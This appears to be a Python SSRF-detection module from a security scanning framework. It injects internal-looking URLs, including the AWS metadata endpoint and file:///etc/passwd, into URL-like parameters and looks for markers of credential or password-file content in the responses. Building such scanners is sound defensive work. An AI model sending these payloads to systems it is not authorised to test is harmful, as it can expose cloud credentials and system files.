"""SSRF candidate check on URL-parameter inputs.

Finds endpoints/params that look like they take a URL, then sends internal-
looking values and inspects the response for SSRF indicators (internal content,
AWS metadata prefix, or server-side fetch error). Non-destructive: only checks
the response, doesn't try to exploit beyond a single internal-looking URL.
"""
import re
import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from base import AttackModule, Result

URL_PARAM_HINTS = ("url", "next", "redirect", "callback", "webhook", "image", "fetch", "proxy", "target", "dest", "link", "src")
SSRF_TARGETS = [
    "http://127.0.0.1:1/",
    "http://169.254.169.254/latest/meta-data/",
    "file:///etc/passwd",
]
SSRF_MARKERS = ("127.0.0.1", "ami-id", "instance-id", "security-credentials", "root:x:0:", "connection refused")


class HttpSsrfCandidateCheck(AttackModule):
    name = "http_ssrf_candidate_check"
    cve = None
    severity = "high"
    applies_to = ()
    kind = "http"

    def check(self, target, session):
        base = target.rstrip("/")
        # check forms with URL-ish input names
        st, _h, body = session.get(base + "/")
        candidates = []
        if st == 200 and body:
            for m in re.finditer(r"<(?:input|textarea)[^>]*name=[\"']([^\"']+)[\"']", body, re.IGNORECASE):
                name = m.group(1)
                if any(h in name.lower() for h in URL_PARAM_HINTS):
                    candidates.append(name)
        # also try GET params on root for URL-ish query names
        for p in URL_PARAM_HINTS:
            candidates.append(p)
        candidates = sorted(set(candidates))
        hits = []
        tested = 0
        for param in candidates[:15]:
            for ssrf in SSRF_TARGETS:
                tested += 1
                url = f"{base}/?{param}={ssrf}"
                st2, _h2, b2 = session.get(url)
                low = (b2 or "").lower()
                for mark in SSRF_MARKERS:
                    if mark in low:
                        hits.append((param, ssrf, mark))
                        break
        if hits:
            return Result(module=self.name, target=target, confirmed=True,
                          severity=self.severity,
                          evidence=f"SSRF indicators from {tested} probes: {hits[:5]}")
        return Result(module=self.name, target=target, confirmed=False,
                      severity=self.severity,
                      evidence=f"{tested} SSRF probes, no internal-content marker in responses")
